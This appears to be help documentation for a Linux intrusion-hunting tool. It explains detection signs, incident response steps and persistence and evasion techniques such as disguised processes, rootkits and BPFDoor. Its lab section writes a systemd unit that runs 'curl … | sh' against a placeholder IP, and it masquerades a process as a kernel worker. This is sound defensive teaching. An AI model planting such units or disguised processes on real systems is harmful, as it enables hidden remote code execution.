# Is someone already inside?

For `tracewarden hunt` (TW-AUD-005), and the signs TW-EXE-006, TW-EXE-007, TW-IDN-005, TW-KRN-002, TW-KRN-006, TW-KRN-007, TW-NET-023 and TW-SUP-003. For a miner, TW-EXE-013: `tracewarden learn mining`.

## What happened

Alerts say what happens from now on. The hunt looks for what was left before: something that starts by itself and fetches a program, a process that hides, a second root. Each sign says when it is
honest, and most are.

**One sign alone** is most often a tool of yours. Read what it names, without running it:

```sh
sudo systemctl cat NAME.service          # what a service runs
sudo ls -l --time-style=full-iso FILE    # when did it come?
rpm -qf FILE                             # which package, on Fedora
dpkg -S FILE                             # which package, on Debian and Ubuntu
ps -o pid,ppid,user,lstart,args -p PID   # what a process is, and since when
```

**Several signs, or one that is never honest** (a hidden process, a shell from afar, a login that accepts anything): do this, in this order.

1. **Unplug the network**, cable and Wi-Fi. Leave the machine on: what is in its memory is lost otherwise.
2. **Change your passwords from another device**, mail first, since it resets the others. Close the sessions that are open everywhere. Revoke SSH keys, and the tokens of GitHub, of npm or of a cloud.
3. **Keep what you found**: `sudo tracewarden hunt --all --json > hunt.json`, and a copy of the files it names, on a USB stick.
4. **Install the system again**, from a USB stick made on another machine. Someone who was root can have left what nobody finds, and removing what you see is not enough.
5. Bring back your documents, not your programs, nor the settings of your shell.

What the list *STARTS BY ITSELF* shows is no sign. Only you can say whether you know each one: do it once, and what comes later stands out.

## How the attack works

Getting in is quick. The rest is made to last:

- **come back** after a restart ([TA0003](https://attack.mitre.org/tactics/TA0003/)): a service with a dull name, a line of cron, an SSH key;
- **not be seen** ([T1564](https://attack.mitre.org/techniques/T1564/)): a folder that starts with a dot, a program called `[kworker/0:1]` as if it were of the kernel
  ([T1036](https://attack.mitre.org/techniques/T1036/)), or a rootkit that takes itself out of the lists ([T1014](https://attack.mitre.org/techniques/T1014/)).

BPFDoor, made public in 2022 after about five years of use, mostly against telephone companies, did both: it removed its own file, took the name of a service, and opened no port. It read every packet, until one
held its password.

A rootkit has to lie everywhere, all the time. It seldom does: `/proc` does not show a process, and the kernel still answers when asked for its number. The hunt compares what several places say of the
same thing.

## How to defend

- Run `sudo tracewarden hunt` once now, then after anything odd. It takes a minute or less on most machines.
- Keep the daemon on: it sees things arrive, which is easier than finding them later.
- Have a copy of your documents that is not plugged in. It makes installing again an evening, and not a tragedy.

**What Tracewarden does:** it reads the files, the processes and the lists of the kernel. It runs no program of the machine, changes nothing and sends nothing.

**What it does not see:**

- someone careful, who changed a program that you installed yourself, or who left nothing on the disk;
- a rootkit good enough to lie everywhere. From a live USB key, the kernel is yours, and nothing hides:

  ```sh
  sudo mount -o ro /dev/sda3 /mnt      # your own partition; on Fedora, add ,subvol=root
  sudo ./tracewarden hunt --root /mnt
  ```

- extensions of a browser or of an editor, programs loaded into the kernel with eBPF, and the firmware.

## Try it in a lab

Nothing here does harm. `203.0.113.7` belongs to nobody, and the service is never started:

1. `printf '[Service]\nExecStart=/bin/sh -c "curl -s http://203.0.113.7/a | sh"\n' | sudo tee /etc/systemd/system/lab.service`
2. `cp /usr/bin/sleep /tmp/lab && (exec -a '[kworker/u8:2]' /tmp/lab 300 &)`
3. `sudo tracewarden hunt` shows both: the service, and the process that passes for the kernel.
4. `sudo rm /etc/systemd/system/lab.service; pkill -f kworker/u8:2; rm /tmp/lab`

## Go further

- [MITRE ATT&CK, Persistence](https://attack.mitre.org/tactics/TA0003/) and [Defense Evasion](https://attack.mitre.org/tactics/TA0005/)
- `tracewarden learn persistence`, `tracewarden learn changed-programs` and `tracewarden learn setuid-programs`
- [Elastic on BPFDoor](https://www.elastic.co/security-labs/a-peek-behind-the-bpfdoor)
- [unhide](https://github.com/YJesus/Unhide), which looks for hidden processes in more ways
- `docs/adr/0041-hunting-for-an-intruder.md`: what is looked at, what is not, and why
